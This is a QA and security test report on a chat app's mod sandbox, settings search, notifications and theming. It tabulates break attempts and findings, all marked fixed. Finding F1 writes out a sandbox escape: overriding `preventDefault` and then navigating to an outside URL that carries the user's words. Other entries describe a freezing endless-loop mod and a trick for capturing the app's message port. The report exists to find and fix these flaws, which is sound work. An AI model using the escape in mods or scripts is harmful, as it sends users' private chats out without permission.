# 12. Mods, settings and look
Tested: 24 December 2026, on the app as of decision 649 (the code lines named below are of that day). What stands under Findings was fixed in decision 650; “odd” rows are as they were, unless they say fixed. Tested again on 28 December 2026 (decision 713): tries 48 to 62, findings F15 to F19.

Files: src/mods.js, src/modshim.js, src/modtheme.js, src/modstate.js, src/modtools.js, src/jail.js, src/runscript.js (frameChannel), src/app/mods-ui.js, src/app/modparts-ui.js, src/app/modhost.js, src/app/settings.js, src/app/settings-search.js, src/settingsearch.js, src/app/core.js (applyPrefs, toast), src/app/render.js (applyChatArt), src/app/engine.js (notices), src/proactive.js, src/app/widgets-ui.js, src/widgetdata.js, src/chartblock.js, src/app/chart-ui.js, src/markdown.js (mermaid), src/app/extras.js (Back button), src/style.css, src/main.js, src/boot.js, src/away.js, src/pluginguard.js, index.html

## What each thing does
### Mods (`mods-sheet`)
| Control | Where | What it does |
|---|---|---|
| Close, More about this (i) | mods-sheet | Closes; explains the sandbox and permissions |
| `mod-list` row | list | Opens the mod's row: its settings, where its parts are, works in, permissions |
| on/off box | row | Starts or stops the mod at once; remembered |
| its own settings (text, number, choice, switch) | row | Saved on `change` in `settings.modPrefs`; the mod hears `settingsChanged` |
| Works in | row | Every chat / chats with assistants / roleplays only |
| `</> Source & logs` | row | Opens `mod-detail-sheet` |
| ↻ Restart | row, only when on | Stops and starts it |
| ↑ Before the others | row, not the first | Puts it first: hooks run in list order |
| ⬆ Update to v… | row, after a check found one | Install screen for the newer version |
| 🗑 Remove | row | Asks, then removes the mod, its storage, settings and what it kept in chats |
| `mod-check` | mods-sheet | Reads the link of each mod again (and the ready-made ones); installs nothing |
| All / Everyday / Roleplay / Developer / Looks | Get more | Which ready-made mods are listed |
| ready-made mod | Get more | Install screen for it |
| `mod-make` | mods-sheet | New chat with the Mod Builder assistant |
| summary "From a file or a link" | mods-sheet | Unfolds the next four |
| `mod-link`, `mod-link-go` | mods-sheet | https link to a .js mod, read and shown on the install screen |
| `mod-file-btn`, `mod-file` | mods-sheet | A .js or .zip mod from the phone |
| `mod-guide-btn` | mods-sheet | Opens the guide (docs/MODS.md) |

### Install, source, guide, panels
| Control | Where | What it does |
|---|---|---|
| Close / `mi-cancel` / Back | mod-install-sheet | Declines; the assistant that asked is told |
| `mi-code-box`, its summary "Show the whole code" | mod-install-sheet | The whole code as text |
| `mi-go` | mod-install-sheet | Install or Update; starts it (one that was off stays off) |
| Close | mod-detail-sheet | Closes; asks first when the code was edited and not saved (713) |
| `mod-detail-code` | mod-detail-sheet | The source, can be edited |
| `mod-detail-save` | mod-detail-sheet | Edited code through the install screen; asks first when the id changed |
| `mod-detail-restart` | mod-detail-sheet | Runs the stored code again; refuses for one switched off |
| `mod-detail-share` | mod-detail-sheet | The mod as a .js file |
| Close | mod-guide-sheet | Closes the guide |
| Close | panel-sheet | Closes |
| panel row | panel-sheet | Opens that mod's page |
| `panel-refresh` | panel-sheet | Draws the page again |
| `panel-back` | panel-sheet | Back to all panels |
| chip, button, ⋮ item, button under a message, strip (tap folds it), own code block | chat | Parts a mod may add, each with its permission |
| `save_mod`, `list_mods`, `read_mod`, `manage_mod` | tools | An assistant installs (always the install screen), lists, reads code or log, tests/switches/removes |

### Settings (`settings-sheet`)
| Control | Where | What it does |
|---|---|---|
| `set-back` | head | From a page to the menu |
| Close, `save-settings` (Done) | settings-sheet | Closes. Every change is saved 350 ms after it anyway; Done also re-applies a new default assistant to an empty chat |
| `set-search` | menu | Finds pages and settings; Enter opens the first; a tap opens the page, unfolds and lights it up |
| 🔑 Account & models, 💬 Chats, ⚡ Shortcuts & recipes, 🧠 Memory, 🎭 Roleplay, 🎛 Roleplay presets, 🛠 Tools & agent, 🔌 Connections, 🔊 Voice, 🔔 Notifications & background, 🎨 Appearance, 📝 Prompts, 💾 Data, 📦 Storage | menu | Open their page |
| `go-mods`, `go-sched` | menu | Open Mods, Scheduled tasks |
| `open-studio`, `open-transcribe` | menu | Open Image Studio, Transcribe audio |

### Speed switches (`settings-sheet`, 💾 Data)
| Control | Where | What it does |
|---|---|---|
| `speed-box` | Data, last | Closed box of the speed switches; its line says how many are not at their default (748) |
| `speed-list` rows | in the box | One switch for each speed-up (src/speedswitch.js), by subject; built when the box opens. The search of Settings reads their list (713, 748) |
| `speed-search` | in the box | Shows only the switches with these words |
| `speed-reset` | in the box | Back to defaults: asks with the number, then removes only what is not at its default |

### Notifications & background (`settings-sheet:notify`)
| Control | Read at | What it does |
|---|---|---|
| `open-sched` | – | Scheduled tasks of every chat |
| `pref-notify` | engine.js:1240, 1274, 1391, 1566 | Notice when a reply ends while the app is away; ticking asks Android |
| `pref-auto-resume` | engine.js:1599 | Tries a Go reply again when the allowance resets |
| `pref-auto-resume-agents` | engine.js:1616 | The same for Claude Code, Antigravity, Codex |
| `pref-continue-cut` | cutreply-ui.js:61 | Goes on with a reply Android cut off |
| `pref-keep-awake` | engine.js (`syncAwake`) | Keeps the processor awake while something works (666) |
| `pref-proactive` | engine.js:4948, 4969 | Characters may write first, in chats that allow it |
| `pref-quiet-from`, `pref-quiet-to` | engine.js:4920 | No such message in these hours; over midnight works; emptied = 22:00 / 08:00 |
| `pref-proactive-cap` | engine.js:4952 | At most so many a day, all chats together |
| `open-widgets` | widgets-ui.js | Adds a home-screen widget: next task, new replies, a character, or two buttons. Hidden in a browser |
| `battery-allow` | – | Asks Android to leave the app out of battery saving; only shown when needed |
| `exact-allow` | – | Asks for exact alarms; only shown with "message me first" on and exact off |

### Appearance (`settings-sheet:look`)
| Control | Read at | What it does |
|---|---|---|
| `pref-theme` | core.js:162 | System, dark, AMOLED, light; at once |
| `pref-icons` | main.js:145 | Line, colour, Material, duotone, emoji; at once |
| `accent-row` | core.js:165 | Ten accents, the first is none |
| `pref-tint` | core.js:178 | Your bubbles in the accent |
| `pref-bg`, `pref-bg-rp` | render.js:435 | Background in chats / in roleplay |
| `bg-photo`, `bg-photo-input` | render.js:462 | One photo for both, made smaller |
| `pref-bg-dim` | render.js:445 | How dark the picture is |
| `pref-textsize` | core.js:157 | 14, 16, 18, 20 px |
| `pref-highlight`, `pref-code-collapse`, `pref-code-wrap` | core.js:320 | Colours in code, folding long code, wrapping |

## Tried to break
| # | Feature | What was tried | Result | How we know |
|---|---|---|---|---|
| 1 | sandbox | Fetch, XHR, WebSocket, storage, parent, top page, picture, frame | held | test `mods.spec.js:69`, `:95` |
| 2 | sandbox | `preconnect` and `dns-prefetch` links to a local server | held (no connection; a DNS question alone cannot be seen here) | tried here |
| 3 | sandbox | Built-in `preventDefault` replaced, then `location.href` = local server | BROKE, fixed (F1) | tried here |
| 4 | run_script | The same | BROKE, fixed (F1) | tried here |
| 5 | permissions | The app's message port caught from inside the frame (own getter on `MessageEvent.data`), what it could send with it | held: the port can be had, but the app checks each permission on its own side | port: tried here; checks: read `src/mods.js:462`, test `modservices.test.js:126` |
| 6 | permissions | A cheating mod says it has parts it may not have | held | test `modservices.test.js:126` |
| 7 | parts | The same with `null` as a button | BROKE, fixed (F14) | tried here |
| 8 | start | `while (true) {}` | BROKE, fixed (F2) | tried here, also with Chromium's normal settings |
| 9 | start | Never ready; syntax error; throws | held: stopped after 6 s / said with the line | tests `modservices.test.js:111`, `mods633.test.js:165` |
| 10 | hooks | Slow or throwing hook; guard that fails | held: skipped, a guard refuses | tests `mods.test.js:89`, `mods633.test.js:30` |
| 11 | flood | 1000 toasts, 1000 statuses, 1000 log lines at once | fixed (650); was odd: worst pause 0.8 s, 0.15 s, 0.03 s. 3000 of all three together: 29 s on the loaded test machine. Nothing limits them | tried here |
| 12 | flood | 300 commands added one by one | held (0.3 s) | tried here |
| 13 | storage | 300 KB text | held: refused | tried here |
| 14 | storage | 5 MB inside a `Map` | BROKE, fixed (F7) | tried here |
| 15 | theme | Your text and background in the same colour | odd: allowed, the whole app is then unreadable; only the assistant that installs it is told | read `src/modtheme.js:84` |
| 16 | mod settings | Typing while a mod changes its status | held | test `mods605.spec.js:115` |
| 17 | mod settings | Typing while a mod changes its colours or parts | BROKE, fixed (F5) | tried here |
| 18 | mod settings | Typed, sheet closed with the field in use | BROKE, fixed (F5) | tried here |
| 19 | install | Second install asked while the first is read | BROKE, fixed (F4) | tried here |
| 20 | install | Closed, declined, Back | held: nothing installed, the asker is told | test `mods.spec.js:33`, tried here |
| 21 | update | Newer at the link, one new permission, mod switched off | held: marked (new), 1.10 > 1.9, stays off | kept test `mods650b.spec.js` |
| 22 | update | The link now holds another mod | held: refused by name | kept test |
| 23 | mod.chat.send | In a temporary chat | BROKE, fixed (F6) | tried here |
| 24 | mods and other chats | A mod that kept a chat's id asks for it later, also when it is locked | fixed (650); was odd: `mod.roleplay.get({ chat })` takes any id | read `src/app/modparts-ui.js:249` (not run) |
| 25 | strips | Many pinned panels | held: at most a third of the screen, scrolls | read `src/style.css:2370` |
| 26 | settings switches | Each saved value of these two pages is read where it says | held | read, lines in the tables above |
| 27 | settings search | Empty, spaces, `<b>`, `(`, emoji, capitals | held | tried here |
| 28 | settings search | Every result of 13 words tapped | held; odd: after another sheet was closed, the ad-block lists open their page but are not scrolled to | tried here |
| 29 | settings search | Settings on the page that it does not know | BROKE, fixed (F11) | tried here |
| 30 | notices | Two chats end one after the other, app away | BROKE, fixed (F3) | tried here |
| 31 | notices | Locked chat | held: "A locked chat", no words | read `src/chatlock.js:27` |
| 32 | quiet hours, daily cap | Over midnight, from = to, asleep | held | read `src/proactive.js:17` |
| 33 | widget | Temporary and locked chats, no chat yet | held | read `src/widgetdata.js:15`, test `widgetdata.test.js` |
| 34 | widget | Its character was deleted | fixed (709); was odd: says "Open Chronicle once to fill this" for good | read `WidgetText.java:29` |
| 35 | background | "The persona's picture" on a fresh install, reload | held | tried here |
| 36 | background | "My photo…" and no photo picked | fixed (709); was odd: the list says My photo, nothing is shown; "Change photo" is there | tried here |
| 37 | background | Unreadable photo; photo for roleplay only | held | test `mods605.spec.js:143` |
| 38 | theme | "Follow system", phone goes dark: charts, maps, code | held for charts and code; suspected for maps (see F12) | read `src/app/chart-ui.js:13`, `src/style.css:427`, `src/app/map-ui.js:35` |
| 39 | theme | The same with a mermaid diagram | BROKE, fixed (F12) | tried here |
| 40 | light theme | Contrast of all words in all sheets as they are when empty, plus a chat with every kind of text; limit 3:1 | BROKE, fixed (F8), the rest held | tried here |
| 41 | dark theme | The same | held (none under 3:1) | tried here |
| 42 | accents | Words on the main buttons | BROKE, fixed (F9) | tried here |
| 43 | small screen | All sheets at 320×568 with the largest text | BROKE, fixed (F10), the rest held; odd: the message box is so narrow that "Message…" breaks in two | tried here |
| 44 | charts | 25,000 made-up charts (0, below zero, 1e14, gaps, Arabic, HTML, 1 to 40 points, all kinds) | held: no broken numbers | tried here |
| 45 | Back | Guide over Mods over Settings page, menu, drawer, then leave | held | kept test |
| 46 | Back | Full terminal, voice mode | BROKE, fixed (F13) | tried here |
| 47 | Back | While a reply is written | odd, on purpose: it stops the reply | `docs/DECISIONS.md:7512` |
| 48 | settings search | A speed switch, before Data was ever opened, then tapped | BROKE, fixed (F15) | test `mods713.spec.js` |
| 49 | mod buttons | Pressed again while at work, the mod showing a status meanwhile | BROKE, fixed (F16) | test `mods713.spec.js` |
| 50 | mod buttons | Tapped while the status changes all the time | BROKE, fixed (F16) | test `mods713.spec.js` |
| 51 | parts | A mod installed or switched off while a reply is written | BROKE, fixed (F17) | test `mods713.spec.js` |
| 52 | mod source | Edited, then Close, a tap outside or Back | BROKE, fixed (F18) | test `mods713.spec.js` |
| 53 | slash command of a mod | Slow; another chat opened, words typed, Send tapped again meanwhile | BROKE, fixed (F19) | test `mods713.spec.js` |
| 54 | userMessage hook | Slow; more words typed after Send | BROKE, fixed (F19) | test `mods713.spec.js` |
| 55 | tools | Two mods whose tool names come out alike | held: each has its own name | tried here |
| 56 | app notices (694) | 60,000 made-up replies: notices, tools, emoji, right-to-left, `$&`, code, blank lines; then edited | held: no word lost, no notice counted as words | tried here |
| 57 | settings | Every field is filled and read under the same name | held | tried here (script) |
| 58 | mobile data limit (702) | Typed, then Back or Close with the field in use | held: kept | tried here |
| 59 | sandbox, install question | Code since 650: nothing changed there; `save_mod` always comes to the install screen | held | read, tests of `mods.spec.js`, `mods650.spec.js` run again |
| 60 | tool groups (699), Quick Settings tile (701) | – | held | read, specs run again |
| 61 | mod.chat.send, insert | From a hook of a chat in the background | on purpose: acts on the chat on screen | `docs/MODS.md` |
| 62 | mod code | An unclosed `<!--` and then `<script` in a string | suspected: may not start | read, not run |

## Findings
Repro tests are in `tests/e2e/mods650.spec.js`; each name starts with its number.

### F1. A mod (or a script an assistant wrote) without any network permission can send your words to any site
**Fixed (decision 650).**

Severity: high (private words leak). Confirmed: `F1 a mod without a net: permission…`, `F1 run_script cannot…`.
Steps: mod with no permission to connect; `Event.prototype.preventDefault = function () {}; location.href = 'https://…/?words=…'`. Expected: nothing leaves. Actual: the request arrives with the words, then the mod is stopped, too late. A mod with "chat" can so send your chats out, though the install screen shows no site. The same trick works in run_script, where the words can come from a web page the assistant read.
Cause: the only thing in the way is the frame's own `navigate` listener, which calls `e.preventDefault()` from a prototype the mod can change (`src/modshim.js:14`, `src/runscript.js:48`). The page's Content-Security-Policy does not cover leaving the page.
Fix: put both in a frame inside a frame whose policy has `frame-src 'none'`, as stages already do (`src/stages.js:114`): then the browser itself refuses. Also keep the original `preventDefault` before the mod's code runs.

### F2. A mod with an endless loop freezes the app at every start; there is no way in to switch it off
**Fixed (decision 650).**

Severity: high (app stuck; I see no way out but clearing the app's data, which loses the chats). Confirmed: `F2 a mod that never ends…`: frozen on three starts in a row.
Cause: `src/app/mods-ui.js:564` starts all mods 300 ms after the app; the frame shares the page's thread, so the 6 s limit (`src/mods.js:308`) never gets to run. On a phone: not tried, but WebView has one process for page and frames.
Fix: write "starting mod X" to localStorage before each start and clear it when it is ready. If it is still there at the next start, leave that mod off and say so. The same mark around a call would also cover a loop in a hook.

### F3. When two chats finish in the background, only the last one is notified
**Fixed (decision 650).**

Severity: medium. Confirmed: `F3 two chats finish…`.
Steps: ask in chat A, ask something longer in chat B, leave the app. Expected: a notice for A, then B. Actual: only B; a short reply beside a long agent run is never announced.
Cause: `src/app/engine.js:1247` waits until no chat is writing, and `streamConvId` holds one chat only.
Fix: keep the ids of ended chats in a set and notify each 1.2 s after its own end, if it is not writing again.

### F4. The install screen you are reading can turn into another mod's, and your tap installs that one
**Fixed (decision 650).**

Severity: medium (something installed that you did not read; needs two assistants, or two calls at once). Confirmed: `F4 the install screen…`.
Actual: "first", without permissions, is on screen; "second", with chat, whole prompt and any website, takes its place without a pause; Install installs it. The assistant behind "first" is told that you closed the screen.
Cause: `src/app/mods-ui.js:415` replaces the waiting install.
Fix: queue the second one until the first is answered.

### F5. What you type in a mod's setting is lost
**Fixed (decision 650).**

Severity: medium. Confirmed: two tests, `F5 typing…` and `F5 a mod's setting typed…`.
(a) Any mod that changes its colours, buttons or commands redraws the whole list: after three letters the field is empty. Decision 605 fixed this for the status chip only. (b) Close the sheet with Back while still in the field: nothing is saved.
Cause: `hooks.modsChanged` → `renderList()` (`src/app/mods-ui.js:140`); the fields save on `change` only (`:128`).
Fix: save on `input`, and do not redraw a row while one of its fields has the focus.

### F6. mod.chat.send never works in a temporary chat, and gives a wrong reason
**Fixed (decision 650).**

Severity: low. Confirmed: `F6 mod.chat.send…`.
Actual: "This chat has no message yet", in a chat with messages.
Cause: `src/app/modparts-ui.js:272` looks in `state.convs`, where a temporary chat is not. Fix: ask `conv.messages.length`.

### F7. The 256 KB limit for a mod's data does not count what is in a Map, a Set or a Blob
**Fixed (decision 650).**

Severity: low. Confirmed: `F7 the 256 KB…` (5 MB kept, still there after a restart, saved again with every settings change; a JSON backup would hold `{}` for it).
Cause: `JSON.stringify(next).length` (`src/mods.js:471`). Fix: store `JSON.parse` of that text, as `mod.state` does (`src/modstate.js:41`).

### F8. In the light theme warnings and removed lines can hardly be read
**Fixed (decision 650).**

Severity: low (many places). Confirmed: `F8 warnings…`; contrast 1.8 to 2.1, it should be at least 3, better 4.5.
Where: removed lines in a diff block (`.hljs-deletion`, `style.css:424`, has no light colour, all others do); `.badge.warn`, `.model-desc.warn`, `.warn-text`, `.attach-warn` (all `#e0a43a`). Read only: the same colour in `.ctx-chip.warn`, `.mermaid-error`, `.map-error`; `.insp-role` in green and amber.
Fix: a variable `--warn` with `#b45309` in light (as the Bypass chip has) and `#cf222e` for removed lines.

### F9. With the orange, yellow, green, teal and cyan accents the words on the main buttons can hardly be read
**Fixed (decision 650).**

Severity: low. Confirmed: `F9 the words…`: 2.8, 1.9, 2.3, 2.5, 2.4 in every theme.
Cause: `style.css:692` always sets white (`--accent-ink: #fff`). Fix: pick dark or white ink by the accent's brightness.

### F10. On a small screen with the largest text five buttons are cut off at the right
**Fixed (decision 650).**

Severity: low. Confirmed: `F10 no button…` at 320×568: `ctx-compact` by 152 px ("Compact now – summarize…"), `insp-expand` 27, `story-rebuild` 52, `mem-tidy` 33, `pn-push` 37.
Cause: `.ghost-btn` never wraps (`style.css:253`) and a sheet cannot scroll sideways (`:234`). Fix: `white-space: normal` for buttons in a sheet, `flex-wrap` on their rows.

### F11. The settings search does not find quiet hours and a number of other settings
**Fixed (decision 650).**

Severity: low. Confirmed: `F11 the settings search…`: quiet hours, repetition penalty, keep the newest (backups), sign in with GitHub.
Cause: the index takes only the kinds of labels in `ITEMS` (`src/app/settings-search.js:21`); these sit in a plain `<label class="dim">` or a small button. The list of what is missing: the sampler fields, the Install/Start/Sign-in buttons of the agent cards, GitHub, backup buttons.
Fix: also index every `label` that holds a field.

### F12. With "Follow system", diagrams keep the colours of the old look when the phone goes dark
**Fixed (decision 650).**

Severity: low. Confirmed: `F12 with "Follow system"…`. Charts do follow. Read only, suspected: the app's maps do not either (`src/app/map-ui.js:35` watches the chosen theme, not the phone's).
Cause: the redraw is in the change handler of the theme list only (`src/app/settings.js:607`). Fix: do it from the `prefers-color-scheme` listener too (`src/app/core.js:196`).

### F13. Back in the full terminal or in voice mode leaves the app instead of closing them
**Fixed (decision 650).**

Severity: medium. Confirmed with a stand-in for Android's Back: `F13 Back closes…`; the two views were put on screen the way their own code does, not by a real terminal or microphone.
Actual: the app goes to the background and the view is still there on return. Read only: with a sheet open under the terminal, Back closes that hidden sheet; in voice mode, Back while a reply is written stops the reply.
Cause: `src/app/extras.js:1183` knows sheets, the finder and pictures, not `pty-view` and `voice-mode`. Fix: close these two first.

### F14. A mod that sends broken parts stays "running" with nothing in it, and its install never ends
**Fixed (decision 650).**

Severity: low (only a mod that cheats or changes built-ins). Confirmed: `F14 a mod that sends broken parts…`.
Actual: an error nobody sees; `save_mod` waits for ever.
Cause: `allowedParts` reads `b.place` of `null` (`src/mods.js:132`) after the start timer was cleared (`:361`). Fix: drop entries that are not objects, and end in `fail()` on any error there.

### F15 to F19 (tested again, decision 713)
Repro tests: `tests/e2e/mods713.spec.js`. All **fixed (decision 713)**.
- **F15**, low: the settings search did not find the speed switches before Data had been opened, and a tap on one found later went nowhere (the rows are drawn anew).
- **F16**, medium: each status a mod shows drew its buttons beside the message box anew. One at work could be pressed twice, and a tap was lost.
- **F17**, low: a mod installed or switched off while a reply was written did not show on the messages above it, or left dead buttons there.
- **F18**, medium: edited code of a mod was dropped without a question.
- **F19**, medium (touches sending): while a mod's slash command was at work, Send did nothing in any chat, and at its end the box was overwritten, also that of another chat. Words typed after Send while a hook read the message were wiped.

## Not covered
- On a real phone: everything native (notices, widgets, battery and exact-alarm buttons, status bar colour, Back itself, a looping mod in the WebView).
- Light theme and small screen of sheets with content: lists of chats, mods, files, pull requests and so on were empty; only the chat, the model list and the fixed text of each sheet were measured.
- Colours over pictures and gradients cannot be measured this way.
- `open-widgets` by tapping (hidden in a browser); mod zip files with odd contents; two mods with the same tool name.
- A stage or HTML page that loops when its chat opens: likely the same as F2, not tried.
